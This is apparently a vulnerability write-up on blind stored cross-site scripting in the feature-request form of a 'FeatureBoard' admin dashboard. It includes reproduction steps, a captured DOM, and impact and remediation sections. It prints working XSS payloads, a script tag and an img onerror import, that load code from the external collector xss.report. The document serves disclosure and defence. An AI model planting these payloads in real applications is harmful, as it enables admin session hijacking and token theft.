---
title: "Blind Cross-Site Scripting (XSS) via Unsanitized Feature Title and Submitter Fields on FeatureBoard Admin Dashboard."
date: 2026-11-15
slug: "featureboard"
categories: ["Cross-Site Scripting"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "Blind Cross-Site Scripting (XSS) via Unsanitized Feature Title and Submitter Fields on FeatureBoard Admin Dashboard. Affected URL https://featureboard.pwnedbox.site/ Description A Blind Cross-Site..."
summary: "Blind Cross-Site Scripting (XSS) via Unsanitized Feature Title and Submitter Fields on FeatureBoard Admin Dashboard. Affected URL https://featureboard.pwnedbox.site/ Description A Blind Cross-Site..."
ShowToc: true
TocOpen: false
---
Blind Cross-Site Scripting (XSS) via Unsanitized Feature Title and Submitter Fields on FeatureBoard Admin Dashboard.

## Affected URL

https://featureboard.pwnedbox.site/

## Description

A Blind Cross-Site Scripting (XSS) vulnerability was identified in the feature request submission handler of the FeatureBoard platform. User-supplied input submitted through request fields (such as Feature title and Your name) is stored persistently in the backend database without proper input sanitization, encoding, or output escaping.

When an administrative user reviews submitted feature requests within the admin dashboard inbox, the stored payloads—such as `<script src="https://xss.report/c/vansh"></script>`—are rendered directly into the Document Object Model (DOM). This causes the malicious script to execute asynchronously within the administrative user's privileged session context, allowing remote code execution, session hijacking, or administrative action compromise.

## Steps to Reproduce

1. Navigate to the target application public submission interface: `https://featureboard.pwnedbox.site/#submit`.
2. Locate the feature request submission form and inject JavaScript payloads into input fields (e.g., entering `'"&><script src="https://xss.report/c/vansh"></script>` into the Feature title and Your name fields).
3. Submit the feature request form.
4. Log into the administrative control panel where stored requests are reviewed (`https://featureboard.pwnedbox.site/admin/` inbox view).
5. Observe that the stored payload executes in the DOM of the administrative dashboard, firing requests to the external collector (`xss.report`).

## POC
![](poc1.png)
![](poc2.png)

### Vulnerable DOM Snippet

```html
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Admin dashboard</title><link rel="stylesheet" href="../assets/style.css"></head><body class="adminbody"><header class="adminnav"><div class="wrap nav"><a class="brand" href="../index.php"><span class="mark">F</span> FeatureBoard Admin</a><nav class="links"><a href="../index.php">View board</a><a href="logout.php">Log out</a></nav></div></header><div class="admin-shell"><aside class="side"><a class="active" href="index.php">Overview</a><a href="index.php?status=under_review">Needs review</a><a href="index.php?status=planned">Planned</a><a href="index.php?status=in_progress">In progress</a><a href="index.php?status=shipped">Shipped</a></aside><main class="main"><div style="display:flex;justify-content:space-between;align-items:end;gap:15px"><div><div class="eyebrow">Operations</div><h1 style="font-family:'Space Grotesk';margin:8px 0">Feedback inbox</h1><p style="color:var(--muted)">Every submitted request, vote, and discussion in one place.</p></div></div><div class="metrics"><div class="metric"><b>5</b><span>feature requests</span></div><div class="metric"><b>317</b><span>community votes</span></div><div class="metric"><b>0</b><span>comments</span></div><div class="metric"><b>2</b><span>awaiting review</span></div></div><form class="toolbar" method="get"><input class="input search" name="q" value="" placeholder="Search title, name, email…"><select class="select" name="status" style="max-width:190px"><option value="">All statuses</option><option value="under_review">Under Review</option><option value="planned">Planned</option><option value="in_progress">In Progress</option><option value="shipped">Shipped</option><option value="declined">Declined</option></select><button class="btn">Filter</button></form><div class="tablewrap"><table class="table"><thead><tr><th>Request</th><th>Submitter</th><th>Votes</th><th>Status</th><th>Updated</th></tr></thead><tbody><tr><td><a href="view.php?id=5"><b>'"&gt;<script src="https://xss.report/c/vansh"></script></b></a><br><span style="color:var(--muted)">Product</span></td><td>'"&gt;<script src="https://xss.report/c/vansh"></script><br><span style="color:var(--muted)">asd@gmail.com</span></td><td>0</td><td><span class="status under_review">Under Review</span></td><td>Nov 9, 2026</td></tr><tr><td><a href="view.php?id=4"><b>'"&gt;<img src="" onerror="import('//xss.report/c/cyberbro')"></b></a><br><span style="color:var(--muted)">Mobile</span></td><td>'"&gt;<img src="" onerror="import('//xss.report/c/cyberbro')"><br><span style="color:var(--muted)">hello@gmail.com</span></td><td>0</td><td><span class="status under_review">Under Review</span></td><td>Oct 22, 2026</td></tr><tr><td><a href="view.php?id=1"><b>Offline mode for mobile</b></a><br><span style="color:var(--muted)">Mobile</span></td><td>Maya Chen<br><span style="color:var(--muted)">maya@example.com</span></td><td>148</td><td><span class="status planned">Planned</span></td><td>Oct 18, 2026</td></tr><tr><td><a href="view.php?id=2"><b>Dark mode for the board</b></a><br><span style="color:var(--muted)">Experience</span></td><td>Arjun Mehta<br><span style="color:var(--muted)">arjun@example.com</span></td><td>96</td><td><span class="status in_progress">In Progress</span></td><td>Oct 18, 2026</td></tr><tr><td><a href="view.php?id=3"><b>Export feedback to CSV</b></a><br><span style="color:var(--muted)">Admin</span></td><td>Nora Patel<br><span style="color:var(--muted)">nora@example.com</span></td><td>73</td><td><span class="status shipped">Shipped</span></td><td>Oct 18, 2026</td></tr></tbody></table></div></main></div><script type="module" src="https://static.cloudflareinsights.com/beacon.min.js/vce701823e78c4301a35b7e07294d87301792088814092" integrity="sha512-UKNk8GbxkABxKcXYuLkO16EleLGUkcvJWtpSNmExE0Too3ZaFAxTscNWEc1OdAv5/BikHawapSCaiD2XCmp+Bw==" data-cf-beacon="{&quot;version&quot;:&quot;2024.11.0&quot;,&quot;token&quot;:&quot;534dbc1854e3437aa1164d09110b7f47&quot;,&quot;r&quot;:1,&quot;spa&quot;:2}" crossorigin="anonymous"></script>

<iframe class="html2canvas-container" width="1920" height="382" scrolling="no" data-html2canvas-ignore="true" style="visibility: hidden; position: fixed; left: -10000px; top: 0px; border: 0px;"></iframe></body></html>
```
## Impact
Execution of arbitrary JavaScript code within the high-privilege session of an administrator reviewing stored feature feedback.

Compromise of administrative sessions, potential cookie or token exfiltration, and unauthorized modification of feature request statuses or application data.

Persistent code execution affecting backend triage handlers and product management review panels.

## Remediation
Implement strict context-aware output encoding (such as HTML entity encoding) for all stored user inputs when rendering them in administrative tables, dashboards, or detail views.

Apply strict input validation and sanitization policies on all feature request submission endpoints (Feature title, Submitter Name, Email fields) to reject or neutralize HTML markup and script tags.

Deploy a comprehensive Content Security Policy (CSP) restricting inline script execution and unauthorized external script domains.
